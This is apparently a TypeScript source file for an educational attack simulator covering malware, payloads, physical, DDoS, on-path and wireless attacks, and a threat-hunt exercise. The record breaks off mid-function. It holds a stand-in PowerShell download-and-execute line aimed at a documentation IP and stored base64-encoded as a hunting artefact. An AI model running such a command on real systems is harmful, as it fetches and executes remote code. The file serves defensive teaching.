/* =========================================================
 * Attack simulator for the Lesson 13 lab
 * (Analyze Indicators of Malicious Activity).
 * - Interactive parts: malware, payloads, physical, DDoS,
 *   on-path, wireless (panels call these commands).
 * - Terminal parts: threat hunt, password/credential attacks,
 *   cryptographic attacks, application attacks.
 * Every command emits an `atk` event for the animations.
 * All names, domains and IPs are fictional (.example and
 * documentation ranges).
 * ========================================================= */

import type { LabEvent, ShellCommand, ShellEnv, SocInfo } from "./types";
import { builtinCommand, fail, txt } from "./shell";
import { fromUtf8, md5, randomBytes, utf8 } from "./crypto";

const ev = (kind: string, ok: boolean, info: SocInfo = {}): LabEvent => ({ type: "atk", kind, ok, info });
const say = (text: string, events: LabEvent[], tone?: "ok" | "err") => ({ stdout: txt(text), events, tone });
const onOff = (v: string | undefined) => {
  if (v !== "on" && v !== "off") fail("use on|off");
  return v === "on";
};

/* =====================================================================
 * 1 · Malware types (by vector)
 * ===================================================================== */

export const MW_SPECIMENS = [
  { id: "docm", file: "invoice_8831.docm", from: "email attachment", type: "virus" },
  { id: "worm", file: "netscan.bin", from: "USB stick in the car park", type: "worm" },
  { id: "trojan", file: "FreeGame_Setup.exe", from: "a gaming forum", type: "trojan" },
  { id: "pup", file: "PDFConverter_Setup.exe", from: "a download site", type: "pup" },
  { id: "fileless", file: "powershell -w hidden -enc …", from: "a link in a phishing email", type: "fileless" },
] as const;
export const MW_TYPES = [
  { id: "virus", label: "Virus (macro)" },
  { id: "worm", label: "Worm" },
  { id: "trojan", label: "Trojan" },
  { id: "pup", label: "PUP / grayware" },
  { id: "fileless", label: "Fileless malware" },
];
/** the office LAN for the worm demo */
export const MW_PCS = [
  { id: "pc1", label: "PC-01", patched: false },
  { id: "pc2", label: "PC-02", patched: false },
  { id: "pc3", label: "PC-03", patched: true },
  { id: "pc4", label: "PC-04", patched: false },
  { id: "pc5", label: "PC-05", patched: true },
  { id: "pc6", label: "PC-06", patched: false },
];

/* =====================================================================
 * 2 · Malware payloads
 * ===================================================================== */

/** free text from the panels arrives URL-encoded with a "v:" prefix */
const decArg = (s: string | undefined) => {
  if (!s) return "";
  try {
    return decodeURIComponent(s.startsWith("v:") ? s.slice(2) : s);
  } catch {
    return s;
  }
};

export const EMPLOYEES = [
  { id: "kevin", name: "Kevin (IT admin)" },
  { id: "omar", name: "Omar (Sales)" },
  { id: "lina", name: "Lina (HR)" },
];
export const C2_COMMANDS = [
  { id: "screenshot", label: "Take a screenshot", icon: "camera" },
  { id: "webcam", label: "Switch on the webcam", icon: "camera" },
  { id: "files", label: "Download Documents\\passwords.xlsx", icon: "file" },
  { id: "ddos", label: "Join a DDoS attack", icon: "zap" },
];

/* =====================================================================
 * 4 · Physical
 * ===================================================================== */

export const BADGE_ID = "04:A1:B3:C2";
export const READER_RANGE_CM = 100;

/* =====================================================================
 * 5 · DDoS
 * ===================================================================== */

export const DNS_QUERY_TYPES = [
  { id: "A", label: "A record (one IP address)", answer: 240 },
  { id: "ANY", label: "ANY (everything the server knows)", answer: 3000 },
];

/* =====================================================================
 * 6 · On-path
 * ===================================================================== */

export const LAN = {
  victim: { ip: "10.0.0.21", mac: "3c:52:82:11:0a:21" },
  gateway: { ip: "10.0.0.1", mac: "00:1a:2b:3c:4d:01" },
  printer: { ip: "10.0.0.30", mac: "00:17:c8:22:5e:30" },
  attacker: { ip: "10.0.0.66", mac: "de:ad:be:ef:00:66" },
};
export const ARP_CLAIMS = [
  { ip: LAN.gateway.ip, label: "10.0.0.1 — the default gateway" },
  { ip: LAN.printer.ip, label: "10.0.0.30 — the office printer" },
  { ip: LAN.victim.ip, label: "10.0.0.21 — Sara's own PC" },
];
export const HOSTS_LINES = [
  { id: "localhost", text: "127.0.0.1       localhost", bad: false },
  { id: "intranet", text: "10.0.20.8       intranet.northwind.example", bad: false },
  { id: "bank", text: "203.0.113.66    bank.example", bad: true },
];

/* =====================================================================
 * 7 · Wireless
 * ===================================================================== */

export const APS = [
  { id: "real", ssid: "Northwind-Corp", bssid: "00:11:22:33:44:55", ch: 6, signal: -67, security: "WPA2-Personal" },
  { id: "twin", ssid: "Northwind-Corp", bssid: "66:77:88:99:aa:bb", ch: 11, signal: -38, security: "WPA2-Personal" },
  { id: "guest", ssid: "Northwind-Guest", bssid: "00:11:22:33:44:56", ch: 1, signal: -71, security: "Open" },
];
/** the access points IT actually installed */
export const AP_INVENTORY = ["00:11:22:33:44:55", "00:11:22:33:44:56"];
export const WIFI_CLIENTS = [
  { id: "sara", label: "sara-laptop", ap: "real" },
  { id: "phone", label: "visitor-phone", ap: "guest" },
];

/* =====================================================================
 * state (interactive parts)
 * ===================================================================== */

export interface AtkState {
  mw: { ran: string[]; fileless: boolean; labels: Record<string, string> };
  pay: { keylogger: boolean; rat: boolean; rootkit: boolean; miner: boolean; bomb: boolean; typed: string; offboarded: string[] };
  phys: { skimmed: boolean; cloned: boolean; smart: boolean; envmon: boolean; coolingOff: boolean; read: "" | "static" | "answer"; card: "" | "static" | "answer" };
  ddos: { synCookies: boolean; scrubbing: boolean };
  op: { poisoned: boolean; dai: boolean; tls12: boolean; hosts: string[] };
  wifi: { pmf: boolean; enterprise: boolean; scanned: boolean; widsRan: boolean; flagged: string[] };
}

export function newAtkState(): AtkState {
  return {
    mw: { ran: [], fileless: false, labels: {} },
    pay: { keylogger: false, rat: false, rootkit: false, miner: false, bomb: false, typed: "", offboarded: [] },
    phys: { skimmed: false, cloned: false, smart: false, envmon: false, coolingOff: false, read: "", card: "" },
    ddos: { synCookies: false, scrubbing: false },
    op: { poisoned: false, dai: false, tls12: false, hosts: HOSTS_LINES.map((l) => l.id) },
    wifi: { pmf: false, enterprise: false, scanned: false, widsRan: false, flagged: [] },
  };
}

/* =====================================================================
 * commands — interactive parts
 * ===================================================================== */

export function atkCommands(s: AtkState): Record<string, ShellCommand> {
  return {
    /* ---------- 1. malware types ---------- */
    mw: async ({ args }) => {
      const [action, a, b] = args;
      if (action === "run") {
        if (!s.mw.ran.includes(a)) s.mw.ran.push(a);
        if (a === "docm") {
          return say(
            "The user opened the document and enabled macros. The macro virus copied itself into 4 more documents on PC-01.\nIt does NOT spread by itself: it needs a host file and a person to open or share it.",
            [ev("mw-virus", false, { id: "docm" })],
            "err"
          );
        }
        if (a === "worm") {
          return say(
            "Nobody clicked anything. The worm scanned the network and copied itself through an unpatched file-sharing (SMB) service:\nPC-01 → PC-02, PC-04 → PC-06.  PC-03 and PC-05 are patched → not infected.\nNetwork load jumped to 94% (worms eat bandwidth).",
            [ev("mw-worm", false, { id: "worm", waves: ["pc1", "pc2,pc4", "pc6"], blocked: ["pc3", "pc5"], load: 94 })],
            "err"
          );
        }
        if (a === "trojan") {
          return say(
            "What the user sees: “FreeGame installed ✓”.\nWhat really happened: a hidden service “GameHelper” was installed and opened TCP port 4444 — a backdoor for the attacker.",
            [ev("mw-trojan", false, { id: "trojan" })],
            "err"
          );
        }
        if (a === "pup") {
          return say(
            "The installer had a PRE-TICKED box: “☑ Install SearchPlus toolbar (recommended)”.\nResult: new homepage (searchplus.example), extra toolbars, pop-up ads, browsing history sent out.\nNot hidden, not exactly a virus — potentially unwanted (grayware).",
            [ev("mw-pup", false, { id: "pup" })],
            "err"
          );
        }
        if (a === "fileless") {
          s.mw.fileless = true;
          return say(
            "PowerShell (a built-in Windows tool) downloaded code straight into MEMORY and ran it — no file was written to disk.\nPersistence: a Run key starts the same PowerShell command at every logon. “Living off the land.”",
            [ev("mw-fileless", false, { id: "fileless" })],
            "err"
          );
        }
        return fail("usage: mw run docm|worm|trojan|pup|fileless");
      }
      if (action === "scan") {
        if (a !== "disk" && a !== "memory") fail("usage: mw scan disk|memory");
        const found = a === "memory" && s.mw.fileless;
        const text =
          a === "disk"
            ? `Antivirus file scan: 0 threats.${s.mw.fileless ? " The fileless malware never touched the disk — there is no FILE to find." : ""}`
            : found
            ? "EDR memory scan: shellcode injected into powershell.exe (PID 5532) → process killed, Run key removed."
            : "EDR memory scan: nothing suspicious in memory.";
        return say(text, [ev("mw-scan", found || a === "disk", { id: a, found, fileless: s.mw.fileless })], found ? "ok" : undefined);
      }
      if (action === "label") {
        const spec = MW_SPECIMENS.find((x) => x.id === a);
        if (!spec || !MW_TYPES.some((t) => t.id === b)) fail("usage: mw label <specimen> <type>");
        s.mw.labels[spec!.id] = b;
        const ok = spec!.type === b;
        const correct = MW_SPECIMENS.filter((x) => s.mw.labels[x.id] === x.type).length;
        return say(
          `${ok ? "✔" : "✗"} ${spec!.file} → ${MW_TYPES.find((t) => t.id === b)!.label}. ${correct}/5 labelled correctly.`,
          [ev("mw-label", ok, { id: spec!.id, label: b, correct })],
          ok ? "ok" : "err"
        );
      }
      return fail("usage: mw run|scan|label …");
    },

    /* ---------- 2. payloads ---------- */
    pay: async ({ args }) => {
      const [action, a] = args;
      const P = s.pay;
      if (action === "run") {
        if (a === "keylogger") {
          P.keylogger = true;
          return say("Keylogger installed on Sara's PC. It waits quietly in the background…\nNow log in to the bank as Sara and see what happens.", [ev("pay-installed", false, { id: "keylogger", what: "Keylogger" })], "err");
        }
        if (a === "rat") {
          P.rat = true;
          return say(
            "Remote Access Trojan (RAT) installed. It calls home (beacons) every 60 s to 198.51.100.23:443.\nThe PC is now one of 41,233 bots. Use the C2 console to give it an order.",
            [ev("pay-rat", false, { id: "rat", bots: 41233 })],
            "err"
          );
        }
        if (a === "rootkit") {
          P.rootkit = true;
          return say(
            "Rootkit installed with SYSTEM rights. It replaced system tools (tasklist.exe) so they hide its process “svc_host”, and it cleared the Security log.\nIndicator: missing / out-of-cycle logging.",
            [ev("pay-rootkit", false, { id: "rootkit" })],
            "err"
          );
        }
        if (a === "miner") {
          P.miner = true;
          return say(
            "Cryptojacking: the PC mines cryptocurrency for the attacker.\nCPU: 97–99% all day · fan at full speed · +180 W power.\nIndicator: resource consumption.",
            [ev("pay-miner", false, { id: "miner", cpu: "11,14,96,98,97,99,98,97,99,98" })],
            "err"
          );
        }
        if (a === "bomb") {
          P.bomb = true;
          return say(
            "Kevin (an admin who is about to leave) added cleanup.sh to the daily jobs:\n  if the account “kevin” no longer exists → delete the payroll database\nNothing happens… yet. A logic bomb waits for its trigger.",
            [ev("pay-bomb", false, { id: "planted", phase: "planted" })],
            "err"
          );
        }
        return fail("usage: pay run keylogger|rat|rootkit|miner|bomb");
      }
      if (action === "type") {
        const text = decArg(a).slice(0, 40);
        if (!text) fail("Type a password first.");
        P.typed = text;
        if (!P.keylogger) {
          return say("Sara logged in to the bank. (No keylogger — nobody saw what she typed.)", [ev("pay-typed", true, { id: "typed" })]);
        }
        return say(
          `Every key Sara pressed was recorded and sent to logs.keystroke.example:\n  sara [TAB] ${text} [ENTER]\nIndicator: account compromise — logins Sara never made.`,
          [ev("pay-keylogger", false, { id: "captured", keys: ["s", "a", "r", "a", "[TAB]", ...Array.from(text), "[ENTER]"] })],
          "err"
        );
      }
      if (action === "c2") {
        const c = C2_COMMANDS.find((x) => x.id === a);
        if (!c) fail("usage: pay c2 screenshot|webcam|files|ddos");
        if (!P.rat) return say("No bot answers — install the RAT first.", [ev("pay-c2", true, { id: "nobot", cmd: c!.id })]);
        const result: Record<string, string> = {
          screenshot: "screenshot.png received (1920×1080) — Sara's banking page.",
          webcam: "webcam stream started — the LED on Sara's laptop is ON.",
          files: "passwords.xlsx (14 KB) uploaded to the C2 server.",
          ddos: "Bot joined attack “#5521” — 41,233 bots flood shop.example.",
        };
        return say(`C2 → bot: ${c!.label}\nbot → C2: ${result[c!.id]}`, [ev("pay-c2", false, { id: c!.id, cmd: c!.id, label: c!.label, result: result[c!.id] })], "err");
      }
      if (action === "tasklist") {
        const hidden = P.rootkit;
        return say(
          `Task Manager (running on the infected system):\n  explorer.exe · chrome.exe · svchost.exe · Teams.exe${hidden ? "\n  (no svc_host — the rootkit hides itself from the tools it replaced)" : ""}`,
          [ev("pay-tasklist", !hidden, { id: "tasklist", hidden })],
          hidden ? "err" : undefined
        );
      }
      if (action === "offline") {
        const found = P.rootkit;
        return say(
          found
            ? "Booted from a clean USB and scanned the disk from OUTSIDE the infected system: rootkit found — svc_host.sys + modified tasklist.exe. Rebuild the PC from a clean image."
            : "Offline scan: nothing found.",
          [ev("pay-offline", found, { id: "offline", found })],
          found ? "ok" : undefined
        );
      }
      if (action === "offboard") {
        const emp = EMPLOYEES.find((x) => x.id === a);
        if (!emp) fail("usage: pay offboard kevin|omar|lina");
        if (!P.offboarded.includes(emp!.id)) P.offboarded.push(emp!.id);
        const boom = P.bomb && emp!.id === "kevin";
        return say(
          boom
            ? "HR: Kevin's account disabled (he left the company).\n02:00 — cleanup.sh: account “kevin” missing → payroll database DELETED. The logic bomb went off."
            : `HR: ${emp!.name}'s account disabled. Nothing else happened.`,
          [ev("pay-bomb", !boom, { id: boom ? "triggered" : "disabled", phase: boom ? "triggered" : "nothing", who: emp!.name })],
          boom ? "err" : undefined
        );
      }
      return fail("usage: pay run|type|c2|tasklist|offline|offboard …");
    },

    /* ---------- 4. physical ---------- */
    phys: async ({ args }) => {
      const [action, a, b] = args;
      const p = s.phys;
      if (action === "set") {
        if (a !== "smart" && a !== "envmon") fail("usage: phys set smart|envmon on|off");
        const on = onOff(b);
        p[a as "smart"] = on;
        // the attacker keeps the card cloned earlier — the point is to see the door refuse it now
        const label = a === "smart" ? "Smart badges with a cryptoprocessor (challenge–response)" : "Environmental monitoring (temperature alerts)";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("phys-set", on, { id: a, on, label })]);
      }
      if (action === "skim") {
        const cm = Number(a ?? 50);
        if (cm > READER_RANGE_CM) {
          return say(`Nothing read — Sara is ${cm} cm away. A hidden badge reader only works within about 1 m. Get closer (the lift, the queue at the coffee machine…).`, [ev("phys-skim", true, { id: "far", cm })]);
        }
        if (p.smart) {
          p.skimmed = true;
          p.read = "answer";
          return say("The reader got only a one-time answer to a random challenge — it changes every time, so it's useless to copy.", [ev("phys-skim", true, { id: "smart", smart: true, cm })], "ok");
        }
        p.skimmed = true;
        p.read = "static";
        return say(`From ${cm} cm the hidden reader read Sara's badge: ID ${BADGE_ID}.\nThe badge just repeats the same number every time — a static token.`, [ev("phys-skim", false, { id: "static", badge: BADGE_ID, cm })], "err");
      }
      if (action === "clone") {
        if (!p.skimmed) fail("Read a badge first: move closer than 1 m and click “Read badge”.");
        p.cloned = true;
        p.card = p.read === "answer" ? "answer" : "static";
        if (p.card === "answer") {
          return say(
            "Written to a blank card: the ONE-TIME answer you recorded. The secret key never leaves the chip of Sara's smart badge, so this copy can't answer a NEW challenge.",
            [ev("phys-clone", true, { id: "answer", smart: true })],
            "ok"
          );
        }
        return say(`Badge ID ${BADGE_ID} written to a blank card. The copy looks identical to the reader.`, [ev("phys-clone", false, { id: "cloned", badge: BADGE_ID })], "err");
      }
      if (action === "door") {
        const open = p.cloned && !p.smart;
        return say(
          open
            ? "Server-room door: ACCESS GRANTED (Sara, 22:14).\nIndicator: Sara is at home on the VPN at that same minute — one person can't be in two places."
            : !p.cloned
            ? "Server-room door: ACCESS DENIED — you have no card yet. Read Sara's badge and write it to a blank card first."
            : "Server-room door: ACCESS DENIED — the door sent a random challenge and the copied card can't compute the answer (it only holds the old static ID).",
          [ev("phys-door", !open, { id: open ? "granted" : "denied", smart: p.smart, card: p.cloned })],
          open ? "err" : "ok"
        );
      }
      if (action === "cooling") {
        const off = a === "off";
        p.coolingOff = off;
        if (!off) return say("Cooling back on.", [ev("phys-set", true, { id: "cooling", on: true, label: "Server-room cooling" })]);
        const caught = p.envmon;
        return say(
          caught
            ? "Cooling cut. 23:02 temperature 27 °C → ALERT to the on-call engineer → backup cooling started at 23:09. Servers stay up."
            : "Cooling cut. Temperature climbed 22 → 38 °C in 40 minutes; servers shut down to protect themselves → outage (physical denial of service).",
          [ev("phys-hvac", caught, { id: caught ? "caught" : "outage", envmon: caught })],
          caught ? "ok" : "err"
        );
      }
      return fail("usage: phys skim <cm>|clone|door|cooling on|off|set …");
    },

    /* ---------- 5. DDoS ---------- */
    ddos: async ({ args }) => {
      const [action, a, b] = args;
      const d = s.ddos;
      if (action === "set") {
        if (a !== "syncookies" && a !== "scrubbing") fail("usage: ddos set syncookies|scrubbing on|off");
        const on = onOff(b);
        if (a === "syncookies") d.synCookies = on;
        else d.scrubbing = on;
        const label = a === "syncookies" ? "SYN cookies on the web server" : "Upstream DDoS scrubbing service";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("ddos-set", on, { id: a, on, label })]);
      }
      if (action === "syn") {
        const bots = Math.max(10, Math.min(2000, Number(a) || 500));
        const rate = bots * 240; // SYN/s (each bot ~240 per second)
        // with short timeouts the server can absorb ~30,000 SYN/s before its half-open table is full
        const fill = d.synCookies ? 0 : Math.min(100, Math.round((rate / 30000) * 100));
        const full = fill >= 100;
        const legit = d.synCookies ? 99 : full ? 3 : Math.max(5, 100 - fill);
        return say(
          d.synCookies
            ? `${bots} bots send ${rate.toLocaleString()} SYN/s. With SYN cookies the server keeps NO state for half-open connections → nothing fills up → 99% of real users get in.`
            : full
            ? `${bots} bots send ${rate.toLocaleString()} SYN/s with spoofed sources. The server answers SYN/ACK and waits… the half-open table is FULL (1,024/1,024) → only ${legit}% of real users can connect.`
            : `${bots} bots send ${rate.toLocaleString()} SYN/s — the half-open table is only ${fill}% full and ${legit}% of real users still get in. A DDoS needs MORE bots.`,
          [ev("ddos-syn", d.synCookies || !full, { id: "syn", synCookies: d.synCookies, legit, bots, fill, full })],
          full ? "err" : d.synCookies ? "ok" : undefined
        );
      }
      if (action === "amp") {
        const q = DNS_QUERY_TYPES.find((x) => x.id === (a ?? "ANY").toUpperCase());
        if (!q) fail("usage: ddos amp A|ANY");
        const factor = Math.round(q!.answer / 60);
        const gbps = (0.2 * factor).toFixed(1);
        const full = 0.2 * factor >= 10;
        if (d.scrubbing) {
          return say(
            `The flood (${gbps} Gbps of DNS answers) arrives at the scrubbing centre and is dropped there; only the clean 120 Mbps reaches the shop.`,
            [ev("ddos-amp", true, { id: "amp", scrubbing: true, factor, gbps, qtype: q!.id, full })],
            "ok"
          );
        }
        return say(
          `Reflection: the bots send 60-byte “${q!.id}” queries to 1,000 open resolvers with the SOURCE set to the shop's IP.\nEach answer is ${q!.answer.toLocaleString()} bytes → ×${factor}. The attacker sends 0.2 Gbps — the shop receives ${gbps} Gbps.\n` +
            (full ? "Its 10 Gbps link is 100% full." : `Its 10 Gbps link is only ${Math.round(0.2 * factor * 10)}% full — pick a query type with a BIGGER answer.`),
          [ev("ddos-amp", !full, { id: "amp", scrubbing: false, factor, gbps, qtype: q!.id, full })],
          full ? "err" : undefined
        );
      }
      return fail("usage: ddos syn <bots>|amp A|ANY|set …");
    },

    /* ---------- 6. on-path ---------- */
    op: async ({ args }) => {
      const [action, a, b] = args;
      const o = s.op;
      const gwMac = o.poisoned ? LAN.attacker.mac : LAN.gateway.mac;
      if (action === "set") {
        if (a !== "dai" && a !== "tls12") fail("usage: op set dai|tls12 on|off");
        const on = onOff(b);
        if (a === "dai") {
          o.dai = on;
          if (on) o.poisoned = false; // the switch drops the forged replies, entries age out
        } else o.tls12 = on;
        const label = a === "dai" ? "Dynamic ARP Inspection (DAI) on the switch" : "Bank server: only TLS 1.2 and 1.3";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("op-set", on, { id: a, on, label })]);
      }
      if (action === "arp") {
        return say(
          `Sara's ARP table (arp -a):\n  ${LAN.gateway.ip.padEnd(11)} ${gwMac}   ← default gateway\n  ${LAN.printer.ip.padEnd(11)} ${LAN.printer.mac}\n  ${LAN.attacker.ip.padEnd(11)} ${LAN.attacker.mac}` +
            (o.poisoned ? "\nIndicator: two IP addresses share ONE MAC address — the gateway entry is forged." : ""),
          [ev("op-arp", !o.poisoned, { id: "arp", poisoned: o.poisoned, gwMac })],
          o.poisoned ? "err" : undefined
        );
      }
      if (action === "poison") {
        const claim = a ?? LAN.gateway.ip;
        if (o.dai) {
          return say(
            `DAI: ARP reply “${claim} is at ${LAN.attacker.mac}” doesn't match the DHCP snooping table → dropped, port alert.`,
            [ev("op-poison", true, { id: "blocked", dai: true, claim })],
            "ok"
          );
        }
        if (claim === LAN.gateway.ip) {
          o.poisoned = true;
          return say(
            `Forged ARP replies sent to Sara every 2 s: “${LAN.gateway.ip} is at ${LAN.attacker.mac}”.\nSara believes it → everything she sends to the Internet now goes through the attacker first.`,
            [ev("op-poison", false, { id: "poisoned", claim })],
            "err"
          );
        }
        if (claim === LAN.printer.ip) {
          return say("Sara now sends her PRINT jobs to you — but her logins and web traffic still go to the real gateway. To sit in the middle of her Internet traffic, pretend to be the GATEWAY.", [ev("op-poison", false, { id: "printer", claim })]);
        }
        return say("Telling Sara that HER OWN IP is at your MAC changes nothing for her traffic. Which device does all her Internet traffic go through?", [ev("op-poison", true, { id: "self", claim })]);
      }
      if (action === "login") {
        const stolen = o.poisoned;
        return say(
          stolen
            ? "Sara logs in to http://intranet.example (plain HTTP). The packet passes the attacker on its way to the gateway:\n  POST /login  user=sara&pass=Summer2025!   ← captured"
            : "Sara logs in to http://intranet.example. The traffic goes straight to the gateway.",
          [ev("op-login", !stolen, { id: stolen ? "captured" : "direct", poisoned: o.poisoned })],
          stolen ? "err" : undefined
        );
      }
      if (action === "tls") {
        // a = the versions the attacker LEAVES in Sara's ClientHello, e.g. "1.3,1.2,1.0" or "1.0"
        const offered = (a ?? "1.3,1.2,1.0").split(",").filter(Boolean);
        const best = ["1.3", "1.2", "1.0"].find((v) => offered.includes(v)) ?? "none";
        if (!o.poisoned) {
          return say("Sara opens https://bank.example → TLS 1.3 with AES-GCM. You are NOT in the middle, so your edits never reach her traffic.\nFirst send the forged ARP reply claiming the GATEWAY (10.0.0.1), then forward the edited hello again.", [ev("op-tls", true, { id: "normal", version: "TLS 1.3", offered: offered.join(",") })]);
        }
        if (best === "none") return say("You removed every version — the handshake fails and Sara just sees an error. Leave a weak version in.", [ev("op-tls", true, { id: "empty", offered: "" })]);
        if (best !== "1.0") {
          return say(`Sara's “hello” still offers TLS ${best} → the bank picks TLS ${best}. No downgrade: remove the strong versions.`, [ev("op-tls", true, { id: "strong", version: `TLS ${best}`, offered: offered.join(",") })]);
        }
        if (o.tls12) {
          return say(
            "Only TLS 1.0 is left in Sara's “hello”… but the bank accepts TLS 1.2+ only → it refuses, and the browser's downgrade protection notices the tampering. Handshake aborted, nothing leaked.",
            [ev("op-tls", true, { id: "refused", version: "refused", offered: offered.join(",") })],
            "ok"
          );
        }
        return say(
          "Downgrade attack: Sara's ClientHello now offers only TLS 1.0. The bank still accepts it → TLS 1.0 with the broken RC4 cipher.\nThe attacker breaks it and reads Sara's session cookie.",
          [ev("op-tls", false, { id: "downgraded", version: "TLS 1.0 + RC4", offered: offered.join(",") })],
          "err"
        );
      }
      if (action === "hostsdel") {
        const line = HOSTS_LINES.find((x) => x.id === a);
        if (!line) fail("usage: op hostsdel <line>");
        if (!line!.bad) {
          return say(`✗ “${line!.text.replace(/\s+/g, " ")}” is a normal entry — removing it breaks ${line!.id === "localhost" ? "local programs" : "the intranet"}. Not removed.`, [ev("op-hostsfix", false, { id: line!.id })], "err");
        }
        o.hosts = o.hosts.filter((x) => x !== line!.id);
        return say("Malicious line removed and the DNS cache flushed (ipconfig /flushdns). bank.example → 198.51.100.10 (the real bank).", [ev("op-hostsfix", true, { id: "fixed" })], "ok");
      }
      return fail("usage: op arp|poison <ip>|login|tls <versions>|hostsdel <line>|set …");
    },

    /* ---------- 7. wireless ---------- */
    wifi: async ({ args }) => {
      const [action, a, b] = args;
      const w = s.wifi;
      if (action === "set") {
        if (a !== "pmf" && a !== "enterprise") fail("usage: wifi set pmf|enterprise on|off");
        const on = onOff(b);
        if (a === "pmf") w.pmf = on;
        else w.enterprise = on;
        const label = a === "pmf" ? "802.11w Protected Management Frames (PMF)" : "WPA3-Enterprise + server-certificate check";
        return say(`${label}: ${on ? "ON" : "OFF"}`, [ev("wifi-set", on, { id: a, on, label })]);
      }
      if (action === "scan") {
        w.scanned = true;
        return say(
          APS.map((x) => `${x.ssid.padEnd(16)} ${x.bssid}  ch ${String(x.ch).padEnd(2)}  ${x.signal} dBm  ${x.security}`).join("\n") +
            "\nTwo networks called “Northwind-Corp”…",
          [ev("wifi-scan", true, { id: "scan" })]
        );
      }
      const reconnect = (kind: "wifi-deauth" | "wifi-jam", why: string, extra: Record<string, string | number | boolean>) => {
        if (w.enterprise) {
          return say(
            `${why}\nThe laptop tries the STRONGEST “Northwind-Corp” — the evil twin — but WPA3-Enterprise checks the server certificate: not Northwind's → it refuses and stays with the real access point.`,
            [ev(kind, true, { id: "refused", joined: "real", enterprise: true, ...extra })],
            "ok"
          );
        }
        return say(
          `${why}\nThe laptop reconnects to the STRONGEST “Northwind-Corp” — the evil twin (−38 dBm). A fake portal asks: “Session expired, re-enter your Wi-Fi password”.\nCaptured: Northwind-Corp / Coffee!Morning42 — and all of Sara's traffic now passes the attacker.`,
          [ev(kind, false, { id: "twin", joined: "twin", ...extra })],
          "err"
        );
      }
      if (action === "deauth") {
        const client = WIFI_CLIENTS.find((x) => x.id === a) ?? WIFI_CLIENTS[0];
        if (client.ap !== "real") {
          return say(`${client.label} is on the guest network — kicking it off doesn't bring any company laptop to your twin. Target a device on Northwind-Corp.`, [ev("wifi-deauth", true, { id: "wrong", client: client.label })]);
        }
        if (w.pmf) {
          return say("The attacker sends forged “deauthenticate” frames… the laptop ignores them: with 802.11w they must be signed by the real access point.", [ev("wifi-deauth", true, { id: "ignored", pmf: true, client: client.label })], "ok");
        }
        return reconnect("wifi-deauth", "Forged “deauthenticate” frames that look like they come from the real access point → Sara's laptop is kicked off the Wi-Fi.", { client: client.label });
      }
      if (action === "jam") {
        const ch = Number(a);
        if (ch !== 6) {
          return say(`Channel ${ch} jammed — but Sara's access point is on channel 6, so she doesn't even notice.${ch === 11 ? " (You just jammed your own evil twin.)" : ""}`, [ev("wifi-jam", true, { id: "wrongch", ch })]);
        }
        return reconnect("wifi-jam", "Channel 6 is full of radio noise (wireless denial of service) — no protocol setting can stop radio noise. The laptop loses the real access point.", { ch });
      }
      if (action === "wids") {
        w.widsRan = true;
        return say(
          "Wireless IDS: access points heard right now\n" + APS.map((x) => `  ${x.ssid.padEnd(16)} ${x.bssid}  ch ${x.ch}`).join("\n") + "\n  ⚠ 2,340 deauthentication frames in the last minute\nCompare them with the inventory and flag the rogue one.",
          [ev("wifi-wids", true, { id: "wids" })]
        );
      }
      if (action === "flag") {
        const ap = APS.find((x) => x.bssid === a);
        if (!ap) fail("usage: wifi flag <bssid>");
        const rogue = !AP_INVENTORY.includes(ap!.bssid);
        if (rogue && !w.flagged.includes(ap!.bssid)) w.flagged.push(ap!.bssid);
        return say(
          rogue
            ? `✔ ${ap!.bssid} is NOT in the inventory: a rogue access point (evil twin) using our name. Locate it by signal strength and remove it.`
            : `✗ ${ap!.bssid} is in the inventory — it's one of ours.`,
          [ev("wifi-flag", rogue, { id: ap!.id, bssid: ap!.bssid })],
          rogue ? "ok" : "err"
        );
      }
      return fail("usage: wifi scan|deauth <client>|jam <channel>|wids|flag <bssid>|set …");
    },
  };
}

/* =====================================================================
 * TERMINAL PARTS
 * ===================================================================== */

const wrapBase64: ShellCommand = async (io) => {
  const res = await builtinCommand("base64")(io);
  const out = res.stdout ? fromUtf8(res.stdout) : "";
  if (/DownloadString/.test(out)) {
    return { ...res, events: [...(res.events ?? []), ev("hunt-decode", false, { id: "decode", script: out.trim() })] };
  }
  return res;
};

/* ---------- 3. threat hunt ---------- */

const DECODED = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23:8443/stage2.ps1')";
const ENCODED = btoa(DECODED);

const MITRE: Record<string, { name: string; tactic: string }> = {
  "T1059.001": { name: "Command and Scripting Interpreter: PowerShell", tactic: "Execution" },
  "T1547.001": { name: "Boot or Logon Autostart: Registry Run Keys", tactic: "Persistence" },
  "T1053.005": { name: "Scheduled Task/Job: Scheduled Task", tactic: "Persistence" },
  "T1003.001": { name: "OS Credential Dumping: LSASS Memory", tactic: "Credential Access" },
  "T1021.002": { name: "Remote Services: SMB/Windows Admin Shares (PsExec)", tactic: "Lateral Movement" },
  "T1071.001": { name: "Application Layer Protocol: Web Protocols (C2 beaconing)", tactic: "Command and Control" },
  "T1566.001": { name: "Phishing: Spearphishing Attachment", tactic: "Initial Access" },
};

export function huntEnv(): ShellEnv {
  const files: Record<string, string> = {
    "README.txt":
      "Host pc-hr-21 was flagged by the EDR. Find out what is running, who it talks to,\nhow it survives a reboot, and what it did next. Tools: tasklist, netstat, reg, schtasks, wevtutil, mitre, base64, grep.\n",
    "encoded_cmd.txt": ENCODED + "\n",
  };
  const commands: Record<string, ShellCommand> = {
    tasklist: async () =>
      say(
        "Image Name            PID   Parent           Mem\n" +
          "explorer.exe          1880  userinit.exe     92 MB\n" +
          "chrome.exe            3204  explorer.exe     410 MB\n" +
          "WINWORD.EXE           4120  explorer.exe     88 MB\n" +
          "powershell.exe        5532  WINWORD.EXE      61 MB   ← Word starting PowerShell?\n" +
          "svchost.exe           912   services.exe     23 MB\n" +
          "Teams.exe             6020  explorer.exe     300 MB",
        [ev("hunt-tasklist", false, { id: "tasklist", pid: "5532" })]
      ),
    netstat: async () =>
      say(
        "Proto  Local Address       Foreign Address       State        PID\n" +
          "TCP    10.0.10.21:51210    198.51.100.40:443     ESTABLISHED  3204\n" +
          "TCP    10.0.10.21:51544    198.51.100.23:8443    ESTABLISHED  5532\n" +
          "TCP    10.0.10.21:51601    198.51.100.41:443     ESTABLISHED  6020\n" +
          "TCP    0.0.0.0:445         0.0.0.0:0             LISTENING    4",
        [ev("hunt-netstat", false, { id: "netstat" })]
      ),
    reg: async ({ args }) => {
